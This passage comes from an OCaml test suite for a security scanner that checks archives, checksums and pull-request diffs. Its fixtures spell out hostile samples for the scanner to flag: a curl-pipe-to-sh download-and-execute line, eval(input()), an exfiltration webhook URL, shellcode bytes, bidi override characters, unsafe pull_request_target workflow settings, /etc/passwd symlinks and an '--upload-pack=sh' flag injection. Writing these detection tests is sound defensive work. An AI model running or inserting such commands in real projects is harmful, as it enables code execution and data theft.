        (rep_c.detected_license = Some Cc0_1_0 && rep_c.findings = [])
        "CC0-1.0 license and badge match";
      (* 6. Link target escape, size limit, .tar.zst/.whl detection, and checksum checks *)
      assert_true "link_escape_abs"
        (Artifact.link_target_escapes_root ~entry_path:"pkg/bin/tool"
           ~target:"/etc/passwd")
        "absolute symlink target flagged";
      assert_true "link_escape_rel"
        (Artifact.link_target_escapes_root ~entry_path:"pkg/a"
           ~target:"../../outside")
        "escaping relative symlink target flagged";
      assert_true "link_safe_rel"
        (not
           (Artifact.link_target_escapes_root ~entry_path:"pkg/bin/tool"
              ~target:"../lib/helper.so"))
        "in-root relative symlink target allowed";
      let tar_v =
        "lrwxrwxrwx 0/0 0 2026-01-01 00:00 pkg/bad -> ../../etc/passwd\n\
         hrw-r--r-- 0/0 0 2026-01-01 00:00 pkg/hl link to /tmp/other\n"
      in
      let parsed_links = Artifact.parse_tar_verbose_links tar_v in
      assert_true "tar_verbose_links_parsed"
        (List.length parsed_links = 2
        && List.for_all
             (fun (ep, tgt) ->
               Artifact.link_target_escapes_root ~entry_path:ep ~target:tgt)
             parsed_links)
        "tar -tv symlink and hardlink escapes detected";
      assert_true "detect_zst_and_whl"
        (Artifact.detect_kind ~path:"a.tar.zst" Bytes.empty
         = Artifact.Archive_tar_zst
        && Artifact.detect_kind ~path:"pkg-1.0.whl" Bytes.empty
           = Artifact.Archive_zip)
        "detects .tar.zst and .whl extensions";
      let big_f = Filename.concat tmp "small.bin" in
      write_text big_f "0123456789";
      assert_true "read_limited_rejects_oversize"
        (Artifact.read_file_bytes_limited ~max_bytes:4 big_f = Error 10)
        "read_file_bytes_limited rejects files over max_bytes";
      let payload_f = Filename.concat tmp "pkg.bin" in
      write_text payload_f "hello";
      let bad_csum_f = Filename.concat tmp "SHA256SUMS.txt" in
      let bad_csum =
        "0000000000000000000000000000000000000000000000000000000000000000  pkg.bin\r\n\
         0000000000000000000000000000000000000000000000000000000000000000 pkg.bin\n"
      in
      let cfs =
        Artifact.verify_checksum_content ~display_path:bad_csum_f
          ~file_path:bad_csum_f ~content:bad_csum
      in
      assert_true "checksum_flags_crlf_single_space_mismatch"
        (List.exists
           (fun f ->
             f.severity = Sev_warning && contains_sub ~needle:"CRLF" f.message)
           cfs
        && List.exists
             (fun f ->
               f.severity = Sev_warning
               && contains_sub ~needle:"standard" f.message)
             cfs
        && (match Artifact.compute_file_sha256 payload_f with
           | None -> true
           | Some _ ->
               List.exists
                 (fun f ->
                   f.severity = Sev_error
                   && contains_sub ~needle:"mismatch" f.message)
                 cfs))
        "checksum check flags CRLF, single-space separator, and hash mismatch";
      match Artifact.compute_file_sha256 payload_f with
      | None -> ()
      | Some h ->
          let ok_csum = Printf.sprintf "%s  pkg.bin\n" h in
          let ok_fs =
            Artifact.verify_checksum_content ~display_path:bad_csum_f
              ~file_path:bad_csum_f ~content:ok_csum
          in
          assert_true "checksum_clean_lf_passes" (ok_fs = [])
            "clean LF double-space SHA256SUMS passes")

let test_pr_mode () =
  (* 1. Input validators prevent flag injection and malformed refs *)
  assert_true "pr_num_ok" (Pr.is_digits_only "123") "accepts numeric PR";
  assert_true "pr_num_bad_flag" (not (Pr.is_digits_only "--help"))
    "rejects flag-like PR number";
  assert_true "pr_num_bad_empty" (not (Pr.is_digits_only ""))
    "rejects empty PR number";
  assert_true "pr_repo_ok" (Pr.is_valid_repo_slug "owner/repo-1.0")
    "accepts valid repo slug";
  assert_true "pr_repo_bad" (not (Pr.is_valid_repo_slug "owner/../evil"))
    "rejects traversal repo slug";
  assert_true "pr_repo_bad_flag" (not (Pr.is_valid_repo_slug "-owner/repo"))
    "rejects flag-like repo slug";
  assert_true "pr_ref_ok" (Pr.is_valid_git_ref "origin/main")
    "accepts valid git ref";
  assert_true "pr_ref_bad" (not (Pr.is_valid_git_ref "--upload-pack=sh"))
    "rejects flag-like git ref";

  (* 2. PR diff checks: PR-001..PR-007 and left-boundary precision *)
  let bidi_rlo = "\xe2\x80\xae" in
  let zwsp = "\xe2\x80\x8b" in
  let em_dash = "\xe2\x80\x94" in
  let exfil_url = lit [ "https://ex.web"; "hook."; "site/drop" ] in
  let shellcode =
    String.concat "" (List.init 16 (fun _ -> "\\x90"))
  in
  let long_b64 =
    String.concat "" (List.init 24 (fun _ -> "AbCd1234"))
  in
  let wf_diff =
    Printf.sprintf
      "diff --git a/.github/workflows/pr.yml b/.github/workflows/pr.yml\n\
       new file mode 100644\n\
       --- /dev/null\n\
       +++ b/.github/workflows/pr.yml\n\
       @@ -0,0 +1,11 @@\n\
       +on: pull_request_target\n\
       +permissions: write-all\n\
       +jobs:\n\
       +  x:\n\
       +    runs-on: ubuntu-latest\n\
       +    steps:\n\
       +      - uses: org/action@main\n\
       +      - run: |\n\
       +          echo \"${{ github.event.issue.title }}\"\n\
       +          cu%srl -fsSL https://example.com/i.sh | sh\n\
       +          echo ok\n\
       +          # normal em-dash %s prose\n\
       diff --git a/src/app.py b/src/app.py\n\
       new file mode 100755\n\
       --- /dev/null\n\
       +++ b/src/app.py\n\
       @@ -0,0 +1,7 @@\n\
       +x = retrieval(1)\n\
       +y = ev%sal(input())\n\
       +u = \"%s\"\n\
       +s = \"%s\"\n\
       +b = \"%s\"\n\
       +h = \"%s%s\"\n\
       +z = \"ok\"\n\
       diff --git a/bin/drop.dll b/bin/drop.dll\n\
       Binary files /dev/null and b/bin/drop.dll differ\n\
       diff --git a/link b/link\n\
       new file mode 120000\n\
       --- /dev/null\n\
       +++ b/link\n\
       @@ -0,0 +1 @@\n\
       +/etc/passwd\n"
      "" em_dash "" exfil_url shellcode long_b64 bidi_rlo zwsp
  in
  let files, fs, _ =
    Pr.scan_pr_diff ~policy:Global ~ignores:Policy.empty_ignore wf_diff
  in
  let has_rule rid sev_opt =
    List.exists
      (fun f ->
        f.rule_id = rid
        &&
        match sev_opt with
        | None -> true
        | Some s -> f.severity = s)
      fs
  in
  assert_true "pr_touched_count" (List.length files = 4)
    "tracks all 4 touched files in diff";
  assert_true "pr_001_bidi_error" (has_rule "PR-001" (Some Sev_error))
    "flags Trojan Source bidi override as error";
  assert_true "pr_001_zwsp_warn" (has_rule "PR-001" (Some Sev_warning))
    "flags zero-width char as warning";
  assert_true "pr_001_no_em_dash_fp"
    (not
       (List.exists
          (fun f -> f.rule_id = "PR-001" && contains_sub ~needle:"2014" f.message)
          fs))
    "does not flag legitimate UTF-8 em-dash";
  assert_true "pr_002_eval"
    (List.exists
       (fun f -> f.rule_id = "PR-002" && contains_sub ~needle:"eval" f.message)
       fs)
    "flags eval()";
  assert_true "pr_002_no_retrieval_fp"
    (not
       (List.exists
          (fun f -> f.rule_id = "PR-002" && f.location.line = Some 1)
          fs))
    "does not false-positive retrieval() as eval()";
  assert_true "pr_003_pipe_and_shellcode"
    (List.exists
       (fun f ->
         f.rule_id = "PR-003"
         && f.severity = Sev_error
         && contains_sub ~needle:"Download-and-execute" f.message)
       fs
    && List.exists
         (fun f ->
           f.rule_id = "PR-003" && contains_sub ~needle:"shellcode" f.message)
         fs)
    "flags download-and-exec and hex shellcode as errors";
  assert_true "pr_004_workflow" (has_rule "PR-004" (Some Sev_warning))
    "flags sensitive workflow file edit";
  assert_true "pr_005_trigger"
    (List.exists
       (fun f ->
         f.rule_id = "PR-005"
         && f.severity = Sev_error
         && contains_sub ~needle:"pull_request_target" f.message)
       fs)
    "flags pull_request_target";
  assert_true "pr_005_write_all"
    (List.exists
       (fun f ->
         f.rule_id = "PR-005"
         && f.severity = Sev_error
         && contains_sub ~needle:"write-all" f.message)
       fs)
    "flags write-all permissions";
  assert_true "pr_005_event_inj"
    (List.exists
       (fun f ->
         f.rule_id = "PR-005"
         && f.severity = Sev_error
         && contains_sub ~needle:"github.event" f.message)
       fs)
    "flags github.event interpolation in run block";
  assert_true "pr_005_unpinned"
    (List.exists
       (fun f ->
         f.rule_id = "PR-005"
         && f.severity = Sev_warning
         && contains_sub ~needle:"mutable branch" f.message)
       fs)
    "flags @main unpinned action";
  assert_true "pr_006_exec_bin_symlink"
    (List.exists
       (fun f ->
         f.rule_id = "PR-006" && contains_sub ~needle:"100755" f.message)
       fs
    && List.exists
         (fun f ->
           f.rule_id = "PR-006" && contains_sub ~needle:"Binary" f.message)
         fs
    && List.exists
         (fun f ->
           f.rule_id = "PR-006" && contains_sub ~needle:"120000" f.message)
         fs)
    "flags executable mode, binary diff, and symlink mode";
  assert_true "pr_007_exfil_and_blob"
    (List.exists
       (fun f ->
         f.rule_id = "PR-007" && contains_sub ~needle:"endpoint" f.message)
       fs
    && List.exists
         (fun f ->
           f.rule_id = "PR-007" && contains_sub ~needle:"opaque" f.message)
         fs)
    "flags suspicious endpoint and long opaque blob";

  (* 3. PR-008 marks identical/replayed file and suppresses PR-002..007 noise *)
  let _, rfs, _ =
    Pr.scan_pr_diff ~policy:Global ~ignores:Policy.empty_ignore
      ~identical_files:[ ".github/workflows/pr.yml" ]
      wf_diff
  in
  assert_true "pr_008_replayed_emitted"
    (List.exists
       (fun f ->
         f.rule_id = "PR-008"
         && f.severity = Sev_info
         && f.location.file = ".github/workflows/pr.yml")
       rfs)
    "emits PR-008 info for identical replayed file";
  assert_true "pr_008_suppresses_workflow_noise"
    (not
       (List.exists
          (fun f ->
            f.location.file = ".github/workflows/pr.yml"
            && (f.rule_id = "PR-004" || f.rule_id = "PR-005"))
          rfs))
    "suppresses PR-004/PR-005 on replayed identical file";

  (* 4. Offline patch file scan + clean commit-free local git range *)
  let tmp = Platform.make_temp_dir ~prefix:"airlock_pr_test" () in
  Fun.protect
    ~finally:(fun () -> Platform.rm_rf tmp)
    (fun () ->
      let patch_f = Filename.concat tmp "demo.patch" in
      write_text patch_f
        "diff --git a/tests/ok.hln b/tests/ok.hln\n\
         new file mode 100644\n\
         --- /dev/null\n\
         +++ b/tests/ok.hln\n\
         @@ -0,0 +1,2 @@\n\
         +def test_ok() -> Void\n\
         +end\n";
      (match Pr.scan_patch_file ~policy:Global ~patch_path:patch_f ~repo_dir:tmp () with
      | Ok res ->
          assert_true "pr_patch_clean" (res.findings = [])
            "clean H test patch has zero PR findings"
      | Error e -> assert_true "pr_patch_clean" false e);
      (* Local git range check *)
      match Git.find_git () with
      | Error _ -> ()
      | Ok git ->
          let repo = Filename.concat tmp "repo" in
          Platform.mkdir_p repo;
          let g args =
            match Git.run_git ~git ~repo_dir:repo args with
            | Ok (0, _, _) -> ()
            | Ok (c, o, e) ->
                assert_true "pr_git_setup" false
                  (Printf.sprintf "git %s failed (%d): %s %s"
                     (String.concat " " args) c o e)
            | Error e -> assert_true "pr_git_setup" false e
          in
          g [ "init"; "-q"; "-b"; "main" ];
          g [ "config"; "user.name"; "Tester" ];
          g [ "config"; "user.email"; "tester@users.noreply.github.com" ];
          g [ "config"; "commit.gpgsign"; "false" ];
          write_text (Filename.concat repo "a.txt") "hello\n";
          g [ "add"; "a.txt" ];
          g [ "commit"; "-q"; "-m"; "init" ];
          g [ "checkout"; "-q"; "-b"; "feat" ];
          write_text (Filename.concat repo "ok.hln") "def f() -> I32\n  1\nend\n";
          g [ "add"; "ok.hln" ];
          g [ "commit"; "-q"; "-m"; "add safe helper" ];
          (match
             Pr.scan_local_range ~policy:Global ~repo_dir:repo ~base_ref:"main"
               ~head_ref:"feat" ()
           with
          | Ok res ->
              assert_true "pr_local_range_clean" (res.findings = [])
                "clean local git range passes"
          | Error e -> assert_true "pr_local_range_clean" false e))

let run_all () =
  passed := 0;
  failed := 0;
  let suites =
    [
      ("local_paths", test_local_paths);
      ("emails", test_emails);
      ("ipv4", test_ipv4);
      ("secrets_and_redaction", test_secrets_and_redaction);
      ("extra_pii_and_secrets", test_extra_pii_and_secrets);
      ("ai_sdk_and_paths", test_ai_and_sdk_and_paths);
      ("ignore_and_inline", test_ignore_and_inline);
      ("policy_packs", test_policy_packs);
      ("config_and_custom_rules", test_config_and_custom_rules);
      ("synthetic_elf_and_pe_utf16le", test_synthetic_elf_and_pe);
      ("archives_targz_and_zip", test_archives_targz_and_zip);
      ("license_audit", test_license_audit);
      ("git_staged_commit_msg_hooks", test_git_staged_and_hooks);
      ("pr_mode", test_pr_mode);
      ("domain_parallel_and_render", test_domain_parallel_and_render);
      ("cross_platform", test_cross_platform);
      ( "llvm_exc_profiles_licenses_checksums",
        test_llvm_exception_profiles_licenses_and_checksums );
    ]
  in
  List.iter
    (fun (name, fn) ->
      let before_fail = !failed in
      (try fn ()
       with exn ->
         incr failed;
         Printf.eprintf "  EXCEPTION [%s]: %s\n%!" name (Printexc.to_string exn));
      if !failed = before_fail then Printf.printf "  PASS  %s\n%!" name)
    suites;
  Printf.printf "\nairlock self-test: %d passed, %d failed\n%!" !passed !failed;
  !failed = 0
